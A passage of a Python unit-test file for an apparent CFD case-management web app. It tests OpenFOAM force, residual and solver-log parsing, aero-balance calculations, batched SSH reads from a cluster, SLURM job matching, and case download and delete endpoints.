            rows.append(f"{i} 0 0 {-i} 0 0 {-i} 0 0 0\n")
        (forces_dir / "force.dat").write_text("".join(rows))

        res = asyncio.run(api_telemetry_forces(case_name))
        self.assertFalse(res["is_symmetry"])
        self.assertEqual(res["components"]["force"]["latest"]["total"], [0.0, 0.0, -100.0])
        self.assertEqual(res["components"]["force"]["average"]["total"], [0.0, 0.0, -50.5])
        self.assertAlmostEqual(res["drag_avg"], 50.5, places=2)

    def test_telemetry_solver_diagnostics(self):
        """Solver-health endpoint reports continuity, linear effort, timing, and ETA."""
        case_name = "test_case_solver_diag"
        case_dir = Path("cases") / case_name
        case_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))
        (case_dir / "case_config.json").write_text(json.dumps({
            "case_name": case_name,
            "solver": {"end_time": 20},
        }))

        lines = []
        for it in range(1, 4):
            lines.append(f"Time = {it}\n")
            lines.append(
                "GAMG:  Solving for p, Initial residual = 1e-1, Final residual = 1e-3, No Iterations 8\n"
            )
            for var in ("Ux", "Uy", "Uz", "k", "omega"):
                lines.append(
                    f"DILUPBiCGStab:  Solving for {var}, Initial residual = 1e-2, "
                    "Final residual = 1e-4, No Iterations 1\n"
                )
            lines.append(
                "time step continuity errors : sum local = 1e-5, global = 3e-6, cumulative = -1e-3\n"
            )
            lines.append(f"ExecutionTime = {it * 10} s  ClockTime = {it * 12} s\n")
        (case_dir / "log.simpleFoam").write_text("".join(lines))

        # solverInfo.dat carries the per-equation final residual / iters / flag
        # the solver endpoint surfaces as the equations table.
        res_dir = case_dir / "postProcessing" / "residuals" / "0"
        res_dir.mkdir(parents=True, exist_ok=True)
        (res_dir / "solverInfo.dat").write_text(
            "# Time\tU_solver\tUx_initial\tUx_final\tUx_iters\tUy_initial\tUy_final\tUy_iters\t"
            "Uz_initial\tUz_final\tUz_iters\tU_converged\tk_solver\tk_initial\tk_final\tk_iters\t"
            "k_converged\tomega_solver\tomega_initial\tomega_final\tomega_iters\tomega_converged\t"
            "p_solver\tp_initial\tp_final\tp_iters\tp_converged\n"
            "1\tDILUPBiCGStab\t1e-2\t1e-4\t1\t1e-2\t1e-4\t1\t1e-2\t1e-4\t1\tfalse\t"
            "DILUPBiCGStab\t1e-3\t1e-5\t1\ttrue\tDILUPBiCGStab\t1e-3\t1e-5\t1\ttrue\t"
            "GAMG\t1e-1\t1e-3\t8\ttrue\n"
            "2\tDILUPBiCGStab\t1e-2\t1e-5\t2\t1e-2\t1e-5\t2\t1e-2\t1e-5\t2\ttrue\t"
            "DILUPBiCGStab\t1e-3\t1e-6\t1\ttrue\tDILUPBiCGStab\t1e-3\t1e-6\t1\ttrue\t"
            "GAMG\t1e-1\t1e-4\t5\ttrue\n",
            encoding="utf-8",
        )

        res = asyncio.run(api_telemetry_solver(case_name))
        self.assertTrue(res["has_data"])
        self.assertEqual(res["total_iterations"], 3)
        self.assertEqual(res["latest_iteration"], 3)
        self.assertEqual(res["latest_linear_iters"], 13)  # p=8 + 5 momentum/turbulence solves
        self.assertAlmostEqual(res["latest_continuity_global"], 3e-6)
        self.assertAlmostEqual(res["iterations_per_second"], 0.1, places=4)
        self.assertAlmostEqual(res["elapsed_seconds"], 30.0, places=2)
        self.assertAlmostEqual(res["eta_seconds"], 170.0, places=1)
        self.assertEqual(len(res["series"]["iterations"]), 3)
        self.assertEqual(len(res["series"]["continuity_global"]), 3)
        # Last solverInfo row wins; strings/flags are parsed, not dropped.
        equations = res["equations"]
        self.assertEqual(equations["p"]["iters"], 5)
        self.assertAlmostEqual(equations["p"]["final"], 1e-4)
        self.assertEqual(equations["p"]["solver"], "GAMG")
        self.assertTrue(equations["p"]["converged"])
        self.assertEqual(equations["Ux"]["iters"], 2)
        self.assertTrue(equations["Ux"]["converged"])
        self.assertEqual(equations["omega"]["solver"], "DILUPBiCGStab")

    def test_parse_solver_diagnostics_restart(self):
        """A restarted run replaces the previous trajectory in the diagnostics parser."""
        text = (
            "Time = 1\nExecutionTime = 5 s\n"
            "Time = 2\nExecutionTime = 10 s\n"
            "Time = 1\nExecutionTime = 4 s\n"
            "Time = 2\nExecutionTime = 8 s\n"
        )
        rows = parse_solver_diagnostics_from_log(text)
        self.assertEqual(sorted(rows), [1.0, 2.0])
        self.assertAlmostEqual(rows[2.0]["execution_time"], 8.0)
        self.assertAlmostEqual(rows[1.0]["execution_time"], 4.0)

    def test_parse_residuals_from_log_names_epsilon(self):
        """epsilon must stay epsilon, not be relabelled as omega."""
        text = (
            "Time = 1\n"
            "DILUPBiCGStab:  Solving for Ux, Initial residual = 0.01, Final residual = 1e-6, No Iterations 1\n"
            "DILUPBiCGStab:  Solving for epsilon, Initial residual = 0.002, Final residual = 1e-6, No Iterations 1\n"
        )
        rows = parse_residuals_from_log(text)
        self.assertEqual(set(rows[1.0]), {"Ux", "epsilon"})
        self.assertAlmostEqual(rows[1.0]["epsilon"], 0.002)

    def test_parse_residuals_from_log_restart(self):
        """A restarted run replaces the old residual trajectory, matching the diagnostics parser."""
        text = (
            "Time = 100\n"
            "DILUPBiCGStab:  Solving for Ux, Initial residual = 0.01, Final residual = 1e-6, No Iterations 1\n"
            "Time = 1\n"
            "DILUPBiCGStab:  Solving for Ux, Initial residual = 0.02, Final residual = 1e-6, No Iterations 1\n"
        )
        rows = parse_residuals_from_log(text)
        self.assertEqual(sorted(rows), [1.0])
        self.assertAlmostEqual(rows[1.0]["Ux"], 0.02)

    def test_parse_residuals_from_log_ignores_execution_time(self):
        """ExecutionTime/ClockTime must not be read as the iteration counter."""
        text = (
            "Time = 7\n"
            "DILUPBiCGStab:  Solving for Ux, Initial residual = 0.01, Final residual = 1e-6, No Iterations 1\n"
            "ExecutionTime = 2502.45 s  ClockTime = 2509 s\n"
        )
        rows = parse_residuals_from_log(text)
        self.assertEqual(sorted(rows), [7.0])

    def test_telemetry_includes_stl_files(self):
        """Telemetry payload exposes STL basenames for the 3D aero-load view."""
        case_name = "test_case_stl_files"
        case_dir = Path("cases") / case_name
        forces_dir = case_dir / "postProcessing" / "forces" / "0"
        forces_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))

        (case_dir / "case_config.json").write_text(json.dumps({
            "case_name": case_name,
            "stl_files": ["some/path/wing.STL", "rear.stl"],
            "flow": {"velocity": 16.67},
            "domain_faces": {"-x": "farField", "+x": "farField", "-y": "ground",
                             "+y": "farField", "+z": "inlet", "-z": "outlet"},
        }))
        rows = [
            "# Time total_x total_y total_z pressure_x pressure_y pressure_z "
            "viscous_x viscous_y viscous_z\n"
        ]
        for i in range(1, 10):
            rows.append(f"{i} 0 -50 -20 0 -50 -20 0 0 0\n")
        (forces_dir / "force.dat").write_text("".join(rows))

        res = asyncio.run(api_telemetry_forces(case_name))
        self.assertEqual(res["stl_files"], ["wing.STL", "rear.stl"])

    def test_telemetry_aero_balance_cop(self):
        """CoP + front/rear aero split from force, moment, wheelbase and static %."""
        case_name = "test_case_balance"
        case_dir = Path("cases") / case_name
        forces_dir = case_dir / "postProcessing" / "forces" / "0"
        forces_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))

        (case_dir / "case_config.json").write_text(json.dumps({
            "case_name": case_name,
            "flow": {"velocity": 10.0},
            "fluid": {"rho": 1.0},
            "force_refs": {"Aref": 1.0, "lRef": 1.0, "CofR": [0, 0, 0]},
            "vehicle": {"wheelbase": 2.0, "front_weight_pct": 50.0},
            "domain_faces": {"-x": "farField", "+x": "farField", "-y": "ground",
                             "+y": "farField", "+z": "inlet", "-z": "outlet"},
        }))
        force_rows = [
            "# Time total_x total_y total_z pressure_x pressure_y pressure_z "
            "viscous_x viscous_y viscous_z\n"
        ]
        moment_rows = list(force_rows)
        for i in range(1, 25):
            force_rows.append(f"{i} 0 -100 -40 0 -100 -40 0 0 0\n")
            moment_rows.append(f"{i} 50 0 0 50 0 0 0 0 0\n")
        (forces_dir / "force.dat").write_text("".join(force_rows))
        (forces_dir / "moment.dat").write_text("".join(moment_rows))

        res = asyncio.run(api_telemetry_forces(case_name))
        balance = res["balance"]
        self.assertTrue(balance["available"])
        # D=100 N; CoP 0.5 m ahead of CoG -> 75% front.
        self.assertAlmostEqual(balance["front_pct"], 75.0, places=1)
        self.assertAlmostEqual(balance["front_load"], 75.0, places=1)
        self.assertAlmostEqual(balance["rear_load"], 25.0, places=1)
        self.assertAlmostEqual(balance["cop_pct_wheelbase"], 25.0, places=1)
        self.assertAlmostEqual(balance["cop_behind_front_axle"], 0.5, places=2)

    def test_telemetry_aero_balance_requires_vehicle(self):
        """Balance is unavailable when wheelbase/weight distribution are not configured."""
        case_name = "test_case_balance_novehicle"
        case_dir = Path("cases") / case_name
        forces_dir = case_dir / "postProcessing" / "forces" / "0"
        forces_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))
        (case_dir / "case_config.json").write_text(json.dumps({
            "case_name": case_name,
            "flow": {"velocity": 10.0},
            "force_refs": {"Aref": 1.0},
            "domain_faces": {"-x": "farField", "+x": "farField", "-y": "ground",
                             "+y": "farField", "+z": "inlet", "-z": "outlet"},
        }))
        rows = [
            "# Time total_x total_y total_z pressure_x pressure_y pressure_z "
            "viscous_x viscous_y viscous_z\n"
        ]
        for i in range(1, 20):
            rows.append(f"{i} 0 -100 -40 0 -100 -40 0 0 0\n")
        (forces_dir / "force.dat").write_text("".join(rows))
        res = asyncio.run(api_telemetry_forces(case_name))
        self.assertFalse(res["balance"]["available"])

    def test_telemetry_export_csv(self):
        """CSV export includes force history and aligned coefficient columns."""
        case_name = "test_case_export"
        case_dir = Path(f"cases/{case_name}")
        forces_dir = case_dir / "postProcessing" / "forces" / "0"
        coeff_dir = case_dir / "postProcessing" / "forceCoeffs" / "0"
        forces_dir.mkdir(parents=True, exist_ok=True)
        coeff_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))

        (case_dir / "case_config.json").write_text(json.dumps({
            "case_name": case_name,
            "flow": {"velocity": 20.0},
            "fluid": {"rho": 1.2},
            "force_refs": {"Aref": 0.5},
            "domain_faces": {"-x": "farField"},
        }))
        force_lines = [
            "# Time total_x total_y total_z pressure_x pressure_y pressure_z "
            "viscous_x viscous_y viscous_z\n"
        ]
        coeff_lines = [
            "# Force and moment coefficients\n",
            "# Time Cd Cd(f) Cd(r) Cl Cl(f) Cl(r) CmPitch CmRoll CmYaw Cs Cs(f) Cs(r)\n",
        ]
        for i in range(1, 25):
            force_lines.append(f"{i} 10 -200 -60 10 -200 -60 0 0 0\n")
            coeff_lines.append(f"{i} 0.5 0.45 0.05 -1.2 -1.1 -0.1 -0.4 0.1 0.05 0.2 0.15 0.05\n")
        (forces_dir / "force.dat").write_text("".join(force_lines))
        (coeff_dir / "coefficient.dat").write_text("".join(coeff_lines))

        response = asyncio.run(api_telemetry_export(case_name, "csv"))
        text = response.body.decode("utf-8")
        self.assertIn("iteration,drag_N,downforce_N,L_over_D,Cd,Cl", text)
        self.assertIn("attachment", response.headers.get("content-disposition", ""))
        self.assertEqual(len(text.strip().splitlines()), 25)

    def test_api_list_cases_remote_modified_timestamp_update(self):
        """Test that remote cases with newer modified_ts update local_entry and sort properly."""
        case_dir = Path("cases") / "test_sort_case"
        case_dir.mkdir(parents=True, exist_ok=True)
        try:
            # Mock remote case with future timestamp
            remote_case = {
                "name": "test_sort_case",
                "status": "Solving",
                "latest_iter": 700,
                "modified": "2026-09-08 12:00:00",
                "modified_ts": 1900000000.0,
                "fidelity": "standard",
                "velocity": "20.0",
                "direction": "-z",
                "n_procs": 32,
                "stl": "wing.stl",
                "has_forces": True,
                "has_residuals": True,
                "converged": False,
                "downforce": 120.5,
                "drag": 45.2,
                "ld_ratio": 2.66,
            }
            with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
                with patch.object(ClusterSSHClient, "list_remote_cases_detailed", return_value=[remote_case]):
                    cases = asyncio.run(api_list_cases())
                    matched = next((c for c in cases if c["name"] == "test_sort_case"), None)
                    self.assertIsNotNone(matched)
                    self.assertEqual(matched["location"], "Local & Cluster")
                    self.assertEqual(matched["status"], "Solving")
                    self.assertEqual(matched["latest_iter"], 700)
                    self.assertEqual(matched["modified_ts"], 1900000000.0)
                    self.assertEqual(matched["modified"], "2026-09-08 12:00:00")
                    # Should be sorted first due to high modified_ts
                    self.assertEqual(cases[0]["name"], "test_sort_case")
        finally:
            shutil.rmtree(case_dir, ignore_errors=True)

    def test_parse_marked_bundle(self):
        """The batching stream marker parser recovers each file's content."""
        text = (
            f"{FILE_BEGIN}cases/a/postProcessing/forces/0/force.dat\n"
            "# Time total_x total_y total_z\n1 0 -1 -2\n"
            f"\n{FILE_END}\n"
            f"{FILE_BEGIN}cases/a/log.simpleFoam\nTime = 1\n"
            f"\n{FILE_END}\n"
        )
        files = _parse_marked_bundle(text)
        self.assertEqual(
            set(files),
            {"cases/a/postProcessing/forces/0/force.dat", "cases/a/log.simpleFoam"},
        )
        self.assertIn("1 0 -1 -2", files["cases/a/postProcessing/forces/0/force.dat"])
        self.assertIn("Time = 1", files["cases/a/log.simpleFoam"])

    def test_read_remote_bundle_single_command(self):
        """read_remote_bundle reads all specs with one SSH command."""
        c = ClusterSSHClient()
        c.remote_repo_path = "/repo"
        captured = []

        def mock_run(cmd, timeout=30.0):
            captured.append(cmd)
            out = f"{FILE_BEGIN}cases/x/postProcessing/forces/0/force.dat\nrow1\n{FILE_END}\n"
            return (0, out, "")

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(c, "run_command", side_effect=mock_run):
                res = c.read_remote_bundle([
                    ("cases/x/postProcessing/forces/*/force.dat", None),
                    ("cases/x/log.simpleFoam", 100),
                ])
        self.assertEqual(len(captured), 1)
        self.assertIn("tail -n 100", captured[0])
        self.assertEqual(res["cases/x/postProcessing/forces/0/force.dat"], "row1")

    def test_read_remote_bundle_size_mode_sends_only_the_size(self):
        c = ClusterSSHClient()
        c.remote_repo_path = "/repo"
        captured = []

        def mock_run(cmd, timeout=30.0):
            captured.append(cmd)
            return (0, f"{FILE_BEGIN}cases/x/meshDiagnostics/p0/nSurfaceLayers\n123\n{FILE_END}\n", "")

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(c, "run_command", side_effect=mock_run):
                res = c.read_remote_bundle([("cases/x/meshDiagnostics/*/nSurfaceLayers", None, "size")])
        self.assertIn('wc -c < "$f"', captured[0])
        self.assertNotIn("base64", captured[0])
        self.assertEqual(res["cases/x/meshDiagnostics/p0/nSurfaceLayers"], "123")

    def test_telemetry_bundle_leaves_out_layer_fields(self):
        """Regression: a full car's layer fields (~140 MB) made every telemetry read time out."""
        from rapidfoam.web.services.telemetry import _remote_bundle_specs

        specs = _remote_bundle_specs("big_case")
        self.assertFalse(any("nSurfaceLayers" in spec[0] for spec in specs))
        self.assertFalse(any(len(spec) > 2 and spec[2] == "base64" for spec in specs))

    def _layer_fetch(self, size_bytes, field=b"FIELD"):
        """Run read_remote_layer_fields against a fake cluster; return result and commands."""
        import base64 as b64

        from rapidfoam.web.services import telemetry as svc

        captured = []
        path = "cases/layer_case/meshDiagnostics/processor0_0/nSurfaceLayers"

        def mock_run(cmd, timeout=30.0):
            captured.append(cmd)
            if "wc -c" in cmd:
                body = str(size_bytes)
            else:
                body = b64.b64encode(field).decode()
            return (0, f"{FILE_BEGIN}{path}\n{body}\n{FILE_END}\n", "")

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(ClusterSSHClient, "run_command", side_effect=mock_run):
                svc.clear_remote_telemetry_cache()
                result = asyncio.run(svc.read_remote_layer_fields("layer_case"))
                again = asyncio.run(svc.read_remote_layer_fields("layer_case"))
        svc.clear_remote_telemetry_cache()
        return result, again, captured

    def test_large_layer_fields_are_not_fetched(self):
        (data, status), again, captured = self._layer_fetch(141 * 1024 * 1024)
        self.assertEqual(data, [])
        self.assertFalse(status["fetched"])
        self.assertEqual(status["bytes"], 141 * 1024 * 1024)
        self.assertIn("141 MB", status["reason"])
        self.assertIn("download the case", status["reason"])
        self.assertEqual(len(captured), 1, "only the size probe may run")
        self.assertEqual(again, (data, status), "the verdict is cached")

    def test_small_layer_fields_are_fetched_once(self):
        (data, status), again, captured = self._layer_fetch(5, field=b"FIELD")
        self.assertEqual(data, [b"FIELD"])
        self.assertTrue(status["fetched"])
        self.assertEqual(len(captured), 2, "size probe, then one fetch")
        self.assertIn("base64 -w0", captured[1])
        self.assertEqual(again[0], [b"FIELD"])

    def test_mesh_endpoint_explains_skipped_layer_coverage(self):
        from rapidfoam.web.services import telemetry as svc

        checkmesh = "    cells:            2000\n    Max skewness = 1.2 OK.\nMesh OK.\n\nEnd\n"

        def mock_run(cmd, timeout=30.0):
            # The size probe of the layer fields (the telemetry bundle also uses wc -c now).
            if "nSurfaceLayers" in cmd:
                body = f"{FILE_BEGIN}cases/big_mesh/meshDiagnostics/p0/nSurfaceLayers\n{200 * 1024 * 1024}\n"
            else:
                body = f"{FILE_BEGIN}cases/big_mesh/log.checkMesh\n{checkmesh}"
            return (0, body + f"{FILE_END}\n", "")

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(ClusterSSHClient, "run_command", side_effect=mock_run):
                svc.clear_remote_telemetry_cache()
                res = asyncio.run(api_telemetry_mesh("big_mesh"))
        svc.clear_remote_telemetry_cache()
        self.assertTrue(res["has_data"])
        self.assertEqual(res["stats"]["cells"], 2000)
        self.assertFalse(res["first_layer"]["available"])
        self.assertIn("200 MB", res["first_layer"]["note"])

    def test_remote_forces_single_batched_command(self):
        """Force telemetry reads force.dat, moment.dat and coefficient.dat in one command."""
        captured = []

        def mock_run(cmd, timeout=30.0):
            captured.append(cmd)
            return (0, "", "")

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(ClusterSSHClient, "run_command", side_effect=mock_run):
                asyncio.run(api_telemetry_forces("test_case"))

        self.assertEqual(len(captured), 1, "force telemetry should use a single SSH command")
        self.assertIn("postProcessing/forces", captured[0])
        self.assertIn("forceCoeffs", captured[0])

    def test_remote_telemetry_cache_shares_reads(self):
        """The three telemetry endpoints share a single remote read within the TTL."""
        captured = []

        def mock_run(cmd, timeout=30.0):
            captured.append(cmd)
            out = (
                f"{FILE_BEGIN}cases/cache_case/postProcessing/forces/0/force.dat\n"
                "# Time total_x total_y total_z pressure_x pressure_y pressure_z "
                "viscous_x viscous_y viscous_z\n"
                "1 0 -10 -5 0 -10 -5 0 0 0\n"
                f"{FILE_END}\n"
            )
            return (0, out, "")

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(ClusterSSHClient, "run_command", side_effect=mock_run):
                forces = asyncio.run(api_telemetry_forces("cache_case"))
                asyncio.run(api_telemetry_residuals("cache_case"))
                asyncio.run(api_telemetry_solver("cache_case"))

        self.assertEqual(len(captured), 1, "telemetry endpoints must share one remote read")
        self.assertTrue(forces["has_data"])

    def test_remote_residuals_batched_command_no_processor_dirs(self):
        """Remote residual reads are batched into one command without processor* globs."""
        captured_cmds = []

        def mock_run_command(cmd, timeout=5):
            captured_cmds.append(cmd)
            return (1, "", "")

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(ClusterSSHClient, "run_command", side_effect=mock_run_command):
                asyncio.run(api_telemetry_residuals("test_case"))

        self.assertEqual(len(captured_cmds), 1, "residual telemetry should use a single SSH command")
        cmd = captured_cmds[0]
        self.assertNotIn("processor*", cmd)
        self.assertIn("cases/test_case/postProcessing/residuals", cmd)
        self.assertIn("log.simpleFoam", cmd)

    def test_slurm_job_matching_no_short_prefix_collision(self):
        """Test that a short SLURM job name ('EV') does not match a longer case name ('EV_TUR50')."""
        remote_case = {
            "name": "EV_TUR50",
            "status": "Generated",
            "latest_iter": 0,
            "modified": "2026-09-08 07:00:00",
            "modified_ts": 1000.0,
            "fidelity": "standard",
            "velocity": "20.0",
            "direction": "-z",
            "n_procs": 32,
            "stl": "wing.stl",
            "has_forces": False,
            "has_residuals": False,
            "converged": False,
            "downforce": None,
            "drag": None,
            "ld_ratio": None,
        }
        # SLURM queue has an active job named 'EV', not 'EV_TUR50'
        slurm_queue = [
            {"job_id": "12345", "name": "EV", "state": "RUNNING"}
        ]
        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(ClusterSSHClient, "get_slurm_queue", return_value=slurm_queue):
                with patch.object(ClusterSSHClient, "list_remote_cases_detailed", return_value=[remote_case]):
                    cases = asyncio.run(api_list_cases())
                    matched = next((c for c in cases if c["name"] == "EV_TUR50"), None)
                    self.assertIsNotNone(matched)
                    # Must NOT have been hijacked by the 'EV' job into 'Solving'
                    self.assertNotEqual(matched["status"], "Solving")
                    self.assertNotEqual(matched["status"], "Queued")
                    self.assertEqual(matched["status"], "Generated")

    def test_slurm_full_name_prefix_does_not_hijack_finished_case(self):
        """Running job 'alpha_run' must not pin the finished 'alpha_run_fast' to Solving."""
        running_case = {
            "name": "alpha_run",
            "status": "Solving",
            "latest_iter": 120,
            "modified": "2026-10-15 06:00:00",
            "modified_ts": 1000.0,
            "fidelity": "standard",
            "velocity": "20.0",
            "direction": "-z",
            "n_procs": 32,
            "stl": "wing.stl",
            "has_forces": True,
            "has_residuals": True,
            "converged": False,
            "downforce": 100.0,
            "drag": 50.0,
            "ld_ratio": 2.0,
        }
        finished_case = {
            "name": "alpha_run_fast",
            "status": "Converged",
            "latest_iter": 509,
            "modified": "2026-10-15 06:30:00",
            "modified_ts": 2000.0,
            "fidelity": "fast",
            "velocity": "20.0",
            "direction": "-z",
            "n_procs": 32,
            "stl": "wing.stl",
            "has_forces": True,
            "has_residuals": True,
            "converged": True,
            "downforce": 105.0,
            "drag": 51.0,
            "ld_ratio": 2.06,
        }
        slurm_queue = [{"job_id": "333234", "name": "alpha_run", "state": "RUNNING"}]
        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(ClusterSSHClient, "get_slurm_queue", return_value=slurm_queue):
                with patch.object(ClusterSSHClient, "list_remote_cases_detailed",
                                  return_value=[running_case, finished_case]):
                    cases = asyncio.run(api_list_cases())
                    by_name = {c["name"]: c for c in cases}
                    self.assertEqual(by_name["alpha_run"]["status"], "Solving")
                    # The finished sibling keeps its disk verdict, not the other job's state.
                    self.assertEqual(by_name["alpha_run_fast"]["status"], "Converged")

    def test_inactive_remote_case_zombie_solving_transition(self):
        """Test that an inactive remote case without a SLURM job transitions from Solving to Completed."""
        remote_case = {
            "name": "dead_solving_case",
            "status": "Solving",
            "latest_iter": 650,
            "modified": "2026-09-08 00:00:00",
            "modified_ts": 1000.0,  # Old timestamp (> 3 mins ago)
            "fidelity": "standard",
            "velocity": "20.0",
            "direction": "-z",
            "n_procs": 32,
            "stl": "wing.stl",
            "has_forces": True,
            "has_residuals": True,
            "converged": False,
            "downforce": 150.0,
            "drag": 60.0,
            "ld_ratio": 2.5,
        }
        # Empty SLURM queue (job finished or killed)
        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(ClusterSSHClient, "get_slurm_queue", return_value=[]):
                with patch.object(ClusterSSHClient, "list_remote_cases_detailed", return_value=[remote_case]):
                    cases = asyncio.run(api_list_cases())
                    matched = next((c for c in cases if c["name"] == "dead_solving_case"), None)
                    self.assertIsNotNone(matched)
                    # Must transition to Completed rather than being stuck on Solving
                    self.assertEqual(matched["status"], "Completed")

    def test_is_case_running_rejects_short_substring_match(self):
        """A short case name must not match an unrelated longer SLURM job name."""
        c = ClusterSSHClient()
        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(c, "get_slurm_queue", return_value=[{"name": "RP14", "state": "RUNNING"}]):
                self.assertFalse(c.is_case_running("R"))
                self.assertTrue(c.is_case_running("RP14"))
            with patch.object(c, "get_slurm_queue", return_value=[{"name": "cfd_RP14", "state": "PENDING"}]):
                self.assertTrue(c.is_case_running("RP14"))

    def test_is_case_running_ignores_full_name_of_another_case(self):
        """A running sibling must not make a finished prefix-named case look running."""
        c = ClusterSSHClient()
        jobs = [{"name": "alpha_run", "state": "RUNNING"}]
        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(c, "get_slurm_queue", return_value=jobs):
                with patch.object(c, "remote_file_exists",
                                  side_effect=lambda path: path.endswith("/cases/alpha_run")):
                    self.assertTrue(c.is_case_running("alpha_run"))
                    self.assertFalse(c.is_case_running("alpha_run_fast"))

    def test_is_case_running_still_matches_scheduler_truncation(self):
        """A truncated job name still matches when no case carries that exact name."""
        c = ClusterSSHClient()
        jobs = [{"name": "test_afterRe", "state": "RUNNING"}]
        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(c, "get_slurm_queue", return_value=jobs):
                with patch.object(c, "remote_file_exists", return_value=False):
                    self.assertTrue(c.is_case_running("test_afterRefac_fast"))

    def test_remote_merge_does_not_regress_local_progress(self):
        """A stale remote snapshot must not overwrite newer local iteration data."""
        case_name = "test_merge_no_regress"
        case_dir = Path("cases") / case_name
        forces_dir = case_dir / "postProcessing" / "forces" / "0"
        forces_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))
        (case_dir / "case_config.json").write_text(json.dumps({"case_name": case_name}))
        rows = ["# Time total_x total_y total_z pressure_x pressure_y pressure_z viscous_x viscous_y viscous_z\n"]
        for i in range(1, 61):
            rows.append(f"{i} (0 -50 20) (0 0 0) (0 0 0)\n")
        (forces_dir / "force.dat").write_text("".join(rows))

        stale_remote = {
            "name": case_name, "status": "Solving", "latest_iter": 5, "converged": False,
            "modified": "2026-01-01 00:00:00", "modified_ts": 1.0, "fidelity": "standard",
            "velocity": "16.7", "direction": "-z", "n_procs": 32, "stl_name": "geometry.stl",
            "has_forces": True, "has_residuals": True, "downforce": 1.0, "drag": 1.0, "ld_ratio": 1.0,
        }
        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(ssh_client, "get_slurm_queue", return_value=[]):
                with patch.object(ssh_client, "list_remote_cases_detailed", return_value=[stale_remote]):
                    cases = asyncio.run(api_list_cases())
        matched = next(c for c in cases if c["name"] == case_name)
        self.assertEqual(matched["latest_iter"], 60)
        self.assertEqual(matched["location"], "Local & Cluster")

    def test_validation_only_does_not_write_config(self):
        """A validate-only request (no generate/upload) must not persist a config."""
        case_name = "test_validate_no_write"
        cfg_path = Path("configs") / f"{case_name}.json"
        try:
            req = GenerateCaseRequest(
                config={"case_name": case_name, "stl_files": ["sample_wing.stl"]},
                upload_to_cluster=False, generate_remotely=False,
                submit_slurm=False, generate_locally=False,
            )
            asyncio.run(api_case_generate_and_submit(req))
            self.assertFalse(cfg_path.exists())
        finally:
            if cfg_path.exists():
                cfg_path.unlink()

    def test_generate_request_defaults_to_validation_only(self):
        """Omitting generate_locally must not persist a config or generate a case."""
        case_name = "test_default_validation_only"
        cfg_path = Path("configs") / f"{case_name}.json"
        case_dir = Path("cases") / case_name
        try:
            req = GenerateCaseRequest(
                config={"case_name": case_name, "stl_files": ["sample_wing.stl"]},
                upload_to_cluster=False, generate_remotely=False, submit_slurm=False,
            )
            self.assertFalse(req.generate_locally)
            res = asyncio.run(api_case_generate_and_submit(req))
            self.assertTrue(res["success"])
            self.assertFalse(cfg_path.exists())
            self.assertFalse(case_dir.exists())
        finally:
            if cfg_path.exists():
                cfg_path.unlink()
            shutil.rmtree(case_dir, ignore_errors=True)

    def test_concurrent_downloads_reserve_case_atomically(self):
        """Two concurrent download requests must not both start for the same case."""
        import threading

        case_name = "test_concurrent_download"
        case_dir = Path("cases") / case_name
        shutil.rmtree(case_dir, ignore_errors=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))
        self.addCleanup(lambda: _download_progress.pop(case_name, None))

        # Keep the background worker parked so the reservation persists while the
        # second request is processed.
        release = threading.Event()

        def fake_run(_name, _remote, _local, _progress=None):
            release.wait(timeout=5.0)
            return {"files": 0, "dirs": 0, "bytes": 0, "total_bytes": 0}

        req = CaseDownloadRequest(case_name=case_name, overwrite=True)

        async def run_two():
            with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
                with patch.object(ssh_client, "remote_file_exists", return_value=True):
                    with patch.object(ssh_client, "download_directory", side_effect=fake_run):
                        responses = await asyncio.gather(
                            api_case_download(req),
                            api_case_download(req),
                        )
            # Release the parked worker *before* the loop shuts down so the
            # executor does not wait for the timeout.
            release.set()
            await asyncio.sleep(0.05)
            return responses

        responses = list(asyncio.run(run_two()))
        self.assertEqual(sum(1 for r in responses if r.get("started")), 1)
        self.assertEqual(sum(1 for r in responses if r.get("already_running")), 1)

    def test_delete_missing_remote_case_returns_404(self):
        """Deleting a case that exists neither locally nor remotely must 404."""
        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(ssh_client, "run_command", return_value=(1, "", "")):
                with self.assertRaises(HTTPException) as ctx:
                    asyncio.run(api_case_delete("missing_case_xyz"))
                self.assertEqual(ctx.exception.status_code, 404)
            with patch.object(ssh_client, "run_command", return_value=(0, "__DELETED__", "")):
                res = asyncio.run(api_case_delete("present_case_xyz"))
                self.assertTrue(res["success"])

    def test_cancel_job_graceful_stop(self):
